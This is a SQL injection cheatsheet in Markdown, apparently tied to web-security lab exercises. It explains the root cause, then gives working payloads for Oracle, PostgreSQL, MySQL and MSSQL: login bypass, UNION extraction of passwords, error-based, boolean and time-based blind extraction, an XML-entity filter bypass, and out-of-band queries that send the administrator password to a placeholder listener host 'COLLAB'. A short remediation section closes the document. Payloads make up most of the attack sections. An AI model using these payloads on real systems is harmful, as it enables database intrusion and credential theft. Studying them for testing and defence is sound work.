# SQL Injection Cheatsheet

A practical quick-reference covering why SQL injection happens, how to detect and fingerprint database engines, common exploitation payloads across **Oracle**, **PostgreSQL**, **MySQL**, and **Microsoft SQL Server**, and how to fix it properly.

---

## 1. Root Cause of SQL Injection

SQL injection happens when an application builds database queries by concatenating untrusted user input (URL parameters, form fields, cookies, HTTP headers, or XML/JSON values) directly into a SQL string instead of separating SQL logic from user data.

**Example (unsafe string concatenation):**
```sql
-- Intended query on the backend:
SELECT * FROM users WHERE username = '<USER_INPUT>' AND password = '<PASS>';

-- Submitting administrator'-- - as the username:
SELECT * FROM users WHERE username = 'administrator'-- -' AND password = '123';
```
The single quote closes the username string early, and `-- -` comments out the password check, logging the attacker in as `administrator`.

---

## 2. Detection & Database Fingerprinting

### 2.1. Manual Detection Techniques
| Check | Test Payload | What to Look For |
| :--- | :--- | :--- |
| **Syntax breaking** | `'` or `"` | Triggers `500 Internal Server Error` or a database error message, while `'-- -` returns `200 OK`. |
| **Arithmetic / string equivalence** | `id=2-1`, `1+1` (numeric) or `'foo'\|\|'bar'` (string) | Returns the same result as `id=1`, `storeId=2`, or `'foobar'` (useful when quotes are filtered). |
| **Boolean contrast** | `' OR 1=1-- -` vs `' OR 1=2-- -` | Page content changes between true and false conditions (such as a `"Welcome back"` banner appearing or disappearing). |
| **Time delays** | `pg_sleep(5)`, `SLEEP(5)`, `WAITFOR DELAY` | Response pauses for the specified duration when the query executes synchronously. |
| **Out-of-Band (OAST)** | External DNS/HTTP lookup payload | Collaborator logs an incoming DNS or HTTP request when the query runs asynchronously. |

### 2.2. DBMS Syntax & Version Fingerprinting
| Feature | Oracle | PostgreSQL | Microsoft SQL Server (MSSQL) | MySQL |
| :--- | :--- | :--- | :--- | :--- |
| **Comments** | `--` (no trailing space needed) | `--` or `/*...*/` | `--` or `/*...*/` | `-- ` (space required after `--`), `#`, `/*...*/` |
| **String concatenation** | `'foo'\|\|'bar'` | `'foo'\|\|'bar'` | `'foo'+'bar'` | `'foo' 'bar'` or `CONCAT('foo','bar')` |
| **Substring (1-indexed)** | `SUBSTR(str, pos, len)` | `SUBSTRING(str, pos, len)` | `SUBSTRING(str, pos, len)` | `SUBSTRING(str, pos, len)` |
| **Dummy table / quick check** | `FROM dual` required<br>(`SELECT 'a' FROM dual`) | No `FROM` needed<br>(`' \|\| (SELECT '') \|\| '`) | No `FROM` needed | No `FROM` needed |
| **Version query** | `SELECT banner FROM v$version`<br>or `SELECT version FROM v$instance` | `SELECT version()` | `SELECT @@version` | `SELECT @@version` |

---

## 3. Exploitation Techniques by Category

### A. In-band: `WHERE` Clause & Authentication Bypass
- **Why it works:** User input is concatenated straight into a `WHERE` filter or login query without parameterization, letting an attacker close the quote and override the condition or comment out remaining checks.
- **Payloads:**
  ```sql
  -- Bypass product category filter (drops AND released = 1)
  ' OR 1=1-- -

  -- Bypass login password check
  administrator'-- -
  ```

---

### B. In-band: UNION Attacks
- **Why it works:** The application renders SQL query results directly in the HTTP response, allowing an attacker to append rows from other tables via `UNION SELECT` as long as both queries return the **same number of columns** with **compatible data types**.

**4-step workflow:**
1. **Find column count:**
   - Increment `' ORDER BY 1-- -` until the server throws an error (column count = last valid index).
   - Or test `' UNION SELECT NULL-- -`, `' UNION SELECT NULL,NULL-- -` until the response returns `200 OK` *(Oracle requires `FROM dual`)*.
2. **Find text-compatible columns:** Replace each `NULL` one at a time with `'a'` (`' UNION SELECT NULL,'a',NULL-- -`).
3. **Enumerate schema (when table/column names are unknown):**

| Target | Oracle | PostgreSQL / MySQL / MSSQL |
| :--- | :--- | :--- |
| **List tables** | `UNION SELECT table_name, NULL FROM all_tables-- -` | `UNION SELECT table_name, NULL FROM information_schema.tables-- -` |
| **List columns** | `UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name='USERS_...'-- -` | `UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_...'-- -` |

4. **Extract multiple columns through a single text column:**
   - **Oracle / PostgreSQL:** `' UNION SELECT NULL, username \|\| '~' \|\| password FROM users-- -`
   - **MSSQL:** `' UNION SELECT NULL, username + '~' + password FROM users-- -`
   - **MySQL:** `' UNION SELECT NULL, CONCAT(username, '~', password) FROM users-- -`

#### Filter Bypass via XML Encoding
- **Why it works:** A WAF or input filter inspects raw HTTP request text before the backend XML parser decodes XML character entities (`&#xXX;` or `&#DEC;`), letting encoded SQL keywords slip through.
- **Example:**
  ```xml
  <!-- Plaintext blocked by WAF: 1 UNION SELECT username || '~' || password FROM users -->
  <storeId>1 &#x55;NION &#x53;ELECT username || &#x27;~&#x27; || password &#x46;ROM users</storeId>
  ```

---

### C. Error-based SQL Injection

#### 1. Visible Error-based (Verbose SQL Errors)
- **Why it works:** Unhandled database exceptions are printed directly in the HTTP response. Forcing an invalid type conversion leaks the result of a subquery right inside the error message.
- **Payloads by DBMS:**
  - **PostgreSQL:** `' OR 1=CAST((SELECT password FROM users LIMIT 1) AS INT)-- -`
  - **MSSQL:** `' OR 1=CONVERT(INT, (SELECT TOP 1 password FROM users))-- -`
  - **MySQL:** `' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT password FROM users LIMIT 1)))-- -`
  - **Oracle:** `' AND 1=UTL_INADDR.get_host_name((SELECT password FROM users WHERE ROWNUM=1))-- -`

#### 2. Blind Conditional Errors (`200 OK` vs `500 Internal Server Error`)
- **Why it works:** Detailed errors are hidden, but a runtime error (such as division by zero) still triggers an HTTP `500`. Wrapping `1/0` inside a conditional `CASE WHEN` turns the HTTP status into a binary oracle.
- **Oracle payloads:**
  ```sql
  -- Check password length
  ' OR (SELECT CASE WHEN ((SELECT LENGTH(password) FROM users WHERE username='administrator')=20) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a'-- -

  -- Extract character at position 1
  ' OR (SELECT CASE WHEN ((SELECT SUBSTR(password,1,1) FROM users WHERE username='administrator')='a') THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a'-- -
  ```
- **Conditional error equivalents on other engines:**
  - **PostgreSQL:** `CASE WHEN (<cond>) THEN 1/(SELECT 0) ELSE 1 END` (or `CAST(1/0 AS text)`)
  - **MSSQL:** `CASE WHEN (<cond>) THEN 1/0 ELSE 1 END`
  - **MySQL:** `IF(<cond>, (SELECT table_name FROM information_schema.tables), 'a')` (subquery returns more than 1 row)

---

### D. Blind: Boolean-based (Conditional Responses)
- **Why it works:** Neither query output nor SQL errors are shown, but the page changes (for instance, showing or hiding `"Welcome back!"`) depending on whether the injected query returns rows.
- **Payloads:**
  ```sql
  -- Confirm users table and administrator row exist
  ' OR (SELECT 'x' FROM users WHERE username='administrator')='x'-- -

  -- Check password length
  ' OR (SELECT LENGTH(password) FROM users WHERE username='administrator')=20-- -

  -- Brute-force character at position 1 (SUBSTR on Oracle, SUBSTRING elsewhere)
  ' OR (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a'-- -
  ```

---

### E. Blind: Time-based (Time Delays & Data Retrieval)
- **Why it works:** The query runs **synchronously**, but responses give zero content or error differences. Injecting a sleep call inside a conditional statement turns response latency into an oracle.
- **Cookie header note:** When using stacked queries (`;`) inside a `Cookie` header, URL-encode `;` as `%3b` so the server does not split the cookie early.

| DBMS | Simple 10s Delay | Conditional 5s Delay (Character Extraction) |
| :--- | :--- | :--- |
| **PostgreSQL** | `'%3bSELECT+pg_sleep(10)-- -` | `'%3bSELECT+CASE+WHEN+((SELECT+SUBSTRING(password,1,1)+FROM+users+WHERE+username='administrator')='a')+THEN+pg_sleep(5)+ELSE+pg_sleep(0)+END-- -` |
| **MSSQL** | `'%3bWAITFOR+DELAY+'0:0:10'-- -` | `'%3bIF+((SELECT+SUBSTRING(password,1,1)+FROM+users+WHERE+username='administrator')='a')+WAITFOR+DELAY+'0:0:5'-- -` |
| **MySQL** | `'+OR+SLEEP(10)-- -` | `'+AND+IF((SELECT+SUBSTRING(password,1,1)+FROM+users+WHERE+username='administrator')='a',SLEEP(5),0)-- -` |
| **Oracle** | `'+OR+1=dbms_pipe.receive_message(('a'),10)-- -` | `'\|\|(SELECT+CASE+WHEN+(SUBSTR(password,1,1)='a')+THEN+'a'\|\|dbms_pipe.receive_message(('a'),5)+ELSE+NULL+END+FROM+users+WHERE+username='administrator')\|\|'` |

---

### F. Blind: Out-of-Band (OAST / OOB)
- **Why it works:** The query runs **asynchronously** in a background thread, having no effect on HTTP content, status codes, or response timing. Database XML or networking features are abused to force outbound DNS/HTTP requests to an external listener.
- **Cookie header note:** In the XML payload below, encode `;` in `%remote;` as `%3b` and `%` as `%25`.

| DBMS | OOB Trigger (DNS/HTTP Lookup) | Data Exfiltration |
| :--- | :--- | :--- |
| **Oracle** | `'\|\|(SELECT+EXTRACTVALUE(xmltype('<?xml+version="1.0"+encoding="UTF-8"?><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http://COLLAB/">+%25remote%3b]>'),'/l')+FROM+dual)\|\|'` | `'\|\|(SELECT+EXTRACTVALUE(xmltype('<?xml+version="1.0"+encoding="UTF-8"?><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http://'\|\|(SELECT+password+FROM+users+WHERE+username='administrator')\|\|'.COLLAB/">+%25remote%3b]>'),'/l')+FROM+dual)\|\|'` |
| **MSSQL** | `'%3bEXEC+master..xp_dirtree+'//COLLAB/a'-- -` | `'%3bDECLARE+@p+VARCHAR(1024)%3bSELECT+@p=(SELECT+password+FROM+users+WHERE+username='administrator')%3bEXEC('master..xp_dirtree+"//'+@p+'.COLLAB/a"')-- -` |
| **PostgreSQL** | `'%3bCOPY+(SELECT+'')+TO+PROGRAM+'nslookup+COLLAB'-- -` | Embed query output inside the hostname passed to `nslookup` via `COPY ... TO PROGRAM` |
| **MySQL (Windows)** | `'+UNION+SELECT+LOAD_FILE('\\\\COLLAB\\a')-- -` | `'+UNION+SELECT+LOAD_FILE(CONCAT('\\\\',(SELECT+password+FROM+users+WHERE+username='administrator'),'.COLLAB\\a'))-- -` |

---

## 4. Remediation Theory

1. **Parameterized Queries (Prepared Statements):**
   - The database compiles the SQL structure first with parameter placeholders (`?`, `:name`, `$1`) and binds user input afterward.
   - Untrusted input is always treated strictly as literal data, never as executable SQL syntax (this applies equally to cookies, HTTP headers, and XML/JSON fields).
   - For SQL identifiers that cannot be parameterized (such as table names, column names, or `ORDER BY` directions), enforce a strict server-side **allowlist**.

2. **Input Validation & Normalization:**
   - Validate expected formats and types early (cast numeric IDs like `productId` and `storeId` to integers; enforce regex/length checks on cookies like `TrackingId`).
   - When placing a WAF or filter in front of an XML/JSON parser, normalize and decode entities before applying inspection rules.

3. **Safe Error Handling:**
   - Never expose raw database errors or stack traces in HTTP responses; return generic error pages to prevent visible error-based extraction and schema disclosure.

4. **Least Privilege & Network Hardening:**
   - Restrict application database accounts to only the schemas and tables they need (analytics tracking should not have read access to `users`).
   - Disable unnecessary network/OS features (`xp_dirtree`, `COPY TO PROGRAM`, external XML DTD resolution) and block arbitrary outbound DNS/HTTP traffic from database servers via egress firewall rules.
